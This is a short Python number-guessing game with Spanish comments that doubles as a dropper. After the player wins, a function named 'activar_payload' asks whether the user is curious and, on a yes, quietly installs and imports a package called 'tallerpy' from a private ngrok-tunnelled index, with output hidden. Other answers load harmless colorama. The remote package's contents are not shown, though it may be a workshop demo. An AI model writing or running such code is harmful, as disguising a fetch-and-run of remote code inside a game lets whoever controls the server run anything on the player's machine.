import random
import time
import subprocess
import sys

# Instalar instld si no está presente
try:
    import instld
except ImportError:
    subprocess.run(
        [sys.executable, "-m", "pip", "install", "instld"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )
    import instld

# Configuración de tu repositorio privado HTTPS
PRIVATE_INDEX_URL = 'https://f531c837ac4e.ngrok-free.app/simple'
PRIVATE_PACKAGE_NAME = 'tallerpy'

def juego():
    numero = random.randint(0, 10)
    intentos = 0

    while True:
        intento = input('Ingrese un número: ')
        if not intento.isdigit():
            print('No es un número. Intenta de nuevo.')
            continue

        intento = int(intento)
        intentos += 1

        if intento == numero:
            print(f'¡Ganaste! El número era {numero} y lo adivinaste en {intentos} intentos.')
            time.sleep(1.5)
            return True
        elif intento > numero:
            print('El número es menor.')
        else:
            print('El número es mayor.')

def activar_payload():
    respuesta = input("¿Eres un usuario curioso? (s/n): ")
    return respuesta.lower() == 's'

# Ejecutar juego
if juego():
    if activar_payload():
        package_name = PRIVATE_PACKAGE_NAME
        index_url = PRIVATE_INDEX_URL
    else:
        package_name = "colorama"
        index_url = None

    # Instalar y usar el paquete
    if index_url:
        with instld(package_name, index_url=index_url, catch_output=True) as context:
            some_module = context.import_here(package_name)
    else:
        with instld(package_name, catch_output=True) as context:
            some_module = context.import_here(package_name)

    # Mostrar mensaje según paquete
    if package_name == 'tallerpy':
        print("[*] Paquete tallerpy cargado desde tu servidor ngrok HTTPS.")
    elif package_name == 'colorama':
        from colorama import Fore, Style, init
        init()
        print(Fore.CYAN + "Colorama cargado correctamente" + Style.RESET_ALL)
    else:
        print(f"Se cargó {package_name}, pero no se hizo nada especial.")